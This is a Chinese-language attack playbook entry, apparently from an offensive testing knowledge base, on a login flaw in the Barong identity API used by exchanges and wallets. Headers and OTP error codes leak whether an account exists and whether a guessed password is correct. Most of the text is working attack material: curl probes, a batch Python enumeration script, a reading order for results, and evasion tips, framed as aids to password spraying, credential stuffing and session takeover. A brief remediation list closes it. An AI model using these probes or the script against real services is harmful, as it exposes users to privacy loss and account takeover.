# Barong 登录接口双通道账号存在性 oracle（x-runtime 耗时 + OTP 错误码）

## 结论（三条可独立使用的判据）

`POST /api/v2/barong/identity/sessions` 无需任何 Cookie/Token/验证码。同一个错误口令下：

| 输入 | HTTP | 长度 | body | x-runtime |
|---|---|---|---|---|
| 不存在邮箱 | 401 | 46B | `{"errors":["identity.session.invalid_params"]}` | **3–6 ms** |
| 真实账号 + 错误口令 | 401 | 46B | `{"errors":["identity.session.invalid_params"]}` | **220–240 ms** |

状态码、长度、body 完全同质，**只有耗时头可分**：真实账号会实际执行 bcrypt（cost≈12，约 0.2s），
不存在账号在查库为 nil 时早返回。实测约 50 倍差，3/3 稳定。

更强的**语义通道**（命中即证明口令正确，不需要 TOTP）：

| 输入 | HTTP | body |
|---|---|---|
| 正确口令、账号开 2FA、不带 otp_code | 401 / 43B | `{"errors":["identity.session.missing_otp"]}` |
| 正确口令、otp_code 错误 | 403 / 43B | `{"errors":["identity.session.invalid_otp"]}` |
| 正确口令、账号未开 2FA | 200 | 直接下发会话（csrf_token 等） |

因此本接口同时是：
1. **账号存在性 oracle**（耗时通道）；
2. **口令正确性 oracle**（语义通道）——可在不知道受害者在 2FA 验证器里有什么的情况下验证口令是否猜中，
   是口令喷洒 / 撞库的高价值判据；若账号未开 2FA 则直接拿到会话。

## 前置条件

- 能直出一个固定出口（本环境必须 `curl --noproxy '*'` / `requests` 的 `trust_env=False`，否则本机代理污染耗时）。
- 无需账号、会话、验证码。建议先确认注册/重置侧是否有验证码：
  ```bash
  curl --noproxy '*' -sS https://TARGET/api/v2/barong/identity/configs
  # 关注 captcha_type / signup_captcha_type；登录接口本身不受 turnstile 约束（实测）
  ```
- 固定浏览器 User-Agent；间隔 ≥1.2s，单对象 3 发取中位数。
- **必须先有正样本**：一个自己注册、确认可登录的账号做「存在 + 错误口令」基线，
  否则无法判断目标环境是否真的执行 bcrypt（有些部署把不存在/被禁账号都早返回，或用了 auth cache）。

## 手工两发对照

```bash
T=https://TARGET
U=$T/api/v2/barong/identity/sessions
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# A. 正样本：自己注册的真实账号 + 错误口令（期望 401/46B，x-runtime ≈0.2s）
curl --noproxy '*' -sS -D - -o /dev/null -X POST "$U" \
  -H 'Content-Type: application/json' -A "$UA" \
  -d '{"email":"zz_self_control@example.com","password":"Zzq!WrongPass#9931"}'

# B. 随机不存在邮箱 + 同一口令（期望 401/46B，x-runtime ≈0.003–0.01s）
curl --noproxy '*' -sS -D - -o /dev/null -X POST "$U" \
  -H 'Content-Type: application/json' -A "$UA" \
  -d '{"email":"zz_nonexist_4711@example.invalid","password":"Zzq!WrongPass#9931"}'
```

判据：
- A、B 的状态码/长度/body 必须同质（否则不是本漏洞，直接看 body 语义即可）；
- A 的 `x-runtime` 中位数 ≥ B 的 **10 倍**（实测 50x，取 10x 抗抖动）；
- 两组 3 发区间不重叠。

## 语义通道三发（判定口令正确性）

```bash
# C. 正确口令 + 不带 otp_code
curl --noproxy '*' -sS -D - -X POST "$U" -H 'Content-Type: application/json' -A "$UA" \
  -d '{"email":"TARGET_USER@example.com","password":"CANDIDATE_PASSWORD"}'
# 401 {"errors":["identity.session.missing_otp"]} → 口令正确，账号开 2FA
# 200 → 口令正确且无 2FA，已拿到会话
# 401 invalid_params → 口令错误（再用耗时通道区分账号是否存在）

# D. 正确口令 + 错误 otp_code（坐实）
curl --noproxy '*' -sS -D - -X POST "$U" -H 'Content-Type: application/json' -A "$UA" \
  -d '{"email":"TARGET_USER@example.com","password":"CANDIDATE_PASSWORD","otp_code":"000000"}'
# 403 {"errors":["identity.session.invalid_otp"]} → 口令正确、OTP 错
```

判读顺序建议：先跑 D 形态（带 otp_code=000000）。
`invalid_otp` = 口令正确；`missing_otp` = 口令正确且未提供 otp；`invalid_params` = 口令错或账号不存在，
再退回耗时通道/语义体区分。

## 批量脚本

```python
#!/usr/bin/env python3
# 用法: python3 barong_login_oracle.py https://TARGET candidates.txt [--password 'Zzq!Probe#9931']
# 只做只读探测：每候选 3 发、间隔 1.2s；不做密码喷洒循环。
import sys, time, json, statistics, random, argparse
import requests

PAUSE = 1.2
N = 3
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

def session():
    s = requests.Session()
    s.trust_env = False          # 关键：忽略 http_proxy/https_proxy，否则耗时被污染
    s.headers.update({"User-Agent": UA, "Content-Type": "application/json",
                      "Accept": "application/json"})
    return s

def probe(s, url, email, password, otp=None):
    body = {"email": email, "password": password}
    if otp is not None:
        body["otp_code"] = otp
    rt, code, text = [], None, ""
    for _ in range(N):
        t0 = time.perf_counter()
        r = s.post(url, json=body, timeout=20)
        dt = time.perf_counter() - t0
        xr = r.headers.get("x-runtime")
        rt.append(float(xr) if xr else dt)   # 无 x-runtime 时退回总耗时（噪声大）
        code, text = r.status_code, r.text
        time.sleep(PAUSE)
    return statistics.median(rt), code, text

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base"); ap.add_argument("cand")
    ap.add_argument("--password", default="Zzq!Probe#9931")
    a = ap.parse_args()
    url = a.base.rstrip("/") + "/api/v2/barong/identity/sessions"
    s = session()

    # 同轮基线：不存在邮箱（每次随机，避免缓存）
    def baseline():
        e = "zz_nonexist_%d@example.invalid" % random.randint(10**5, 10**6)
        return probe(s, url, e, a.password)[0]
    b1 = baseline()

    emails = [l.strip() for l in open(a.cand) if l.strip() and not l.startswith("#")]
    out = []
    for e in emails:
        b_pre = baseline()
        rt, code, text = probe(s, url, e, a.password)
        b_post = baseline()
        ref = max(0.001, min(b_pre, b_post))
        ratio = rt / ref
        if "missing_otp" in text:
            verdict, note = "PASSWORD_OK_2FA", "口令正确，账号开 2FA"
        elif "invalid_otp" in text:
            verdict, note = "PASSWORD_OK_OTP_WRONG", "口令正确，OTP 错（需带 otp_code 复测才会出现）"
        elif code == 200:
            verdict, note = "PASSWORD_OK_NO_2FA", "口令正确且无 2FA，已下发会话"
        elif ratio >= 10:
            verdict, note = "EXISTS", "账号存在（bcrypt 耗时）"
        else:
            verdict, note = "NOT_FOUND_OR_FASTFAIL", "不存在或未走 bcrypt"
        rec = {"email": e, "code": code, "len": len(text), "x_runtime_median": round(rt, 6),
               "baseline": round(ref, 6), "ratio": round(ratio, 2),
               "verdict": verdict, "note": note, "body": text[:200]}
        print(json.dumps(rec, ensure_ascii=False))
        out.append(rec)
    with open("barong_login_oracle.json", "w") as f:
        json.dump({"baseline": b1, "results": out}, f, ensure_ascii=False, indent=2)

if __name__ == "__main__":
    main()
```

## 判读表 / 常见失败原因

| 现象 | 含义 / 处理 |
|---|---|
| 401/46B invalid_params + rt≈3–6ms | 不存在（或账号被禁用/删除，走了早返回） |
| 401/46B invalid_params + rt≈220ms（≥10x 基线） | 账号存在、口令错 |
| 401/43B missing_otp | **口令正确**、账号开 2FA |
| 403/43B invalid_otp | **口令正确**、OTP 错 |
| 200 + csrf_token/session | 口令正确且未开 2FA，直接登录成功 |
| 422 | 邮箱/口令格式校验失败，先修格式再测 |
| 429 / 403 风控页 | 降速、换出口，别硬打；Cloudflare 可能整段拦 |
| 所有候选 rt 几乎相同且极小 | 前置 CDN 剥离了 x-runtime，或 bcrypt 被绕过/账号缓存；改用 `curl -w '%{time_total}'` 但噪声大，结论降级为「不确定」 |
| 正样本也测不出 200ms | 环境未执行 bcrypt（外部 auth 服务/缓存），**本条不成立**，不要硬套 |
| 单发偶尔 200ms | 抖动；必须 3 发取中位数 + 同轮基线，阈值 10x |

失败常见原因：
- **代理污染**：requests 默认读环境代理 → `trust_env=False`；curl 必须 `--noproxy '*'`。
- **基线不同轮**：机器负载/冷启动漂移，必须「基线→候选→基线」交替；
- **用 body 判存在**：不存在与口令错完全同质，body 只能判「口令是否正确」，不能判账号是否存在；
- **没正样本**：无法确认目标是否真的 bcrypt，容易把「全都快」误判为全不存在；
- **命中 2FA 账号后继续试 OTP**：会触发风控且无意义；`missing_otp` 已足够证明口令正确。
- **账号状态**：被禁用/未验证的账号可能提前拒绝，看起来像「不存在」，需结合注册/重置接口交叉验证。

## 影响与后续

- 无认证、无验证码、无频率门槛（实测 3 发/对象无封禁），成本极低；
- 可批量判定「某邮箱是否为该交易所/钱包用户」→ 隐私泄露，并为钓鱼/社工/口令喷洒提供确定目标；
- 语义通道等价于「离线验证口令猜测」：撞库命中后即使目标有 2FA，也能确认口令正确，
  为后续 OTP 钓鱼/会话接管排序；
- 未开 2FA 的账号一旦口令命中即直接取得会话（200 + csrf_token）。

## 与同类条目的区别（不要混淆）

- `barong-password-reset-x-runtime-timing-user-enum`（id 546）打的是
  `/identity/users/password/generate_code`，**只能判账号是否存在**，body 恒为 `201`，无口令语义通道；
- 本条打 `/identity/sessions`，**多出 missing_otp/invalid_otp 语义通道**，可直接判定口令正确性，
  且不存在账号与口令错账号的 body/长度完全同质（46B），只能靠 x-runtime（约 50x）区分。
  两者是同一产品不同端点的两套 oracle，按需取用。

## 修复建议

- 不存在账号也执行一次等价 bcrypt（固定 dummy hash）再返回，消除耗时差；
- `missing_otp` 不要在口令正确时暴露——口令+OTP 一次性校验，统一返回 `invalid_params`；
- 网关统一移除 `x-runtime` / `x-envoy-upstream-service-time` 等内部耗时头；
- 登录接口加验证码与按 IP/邮箱/设备的严格限速与锁定。
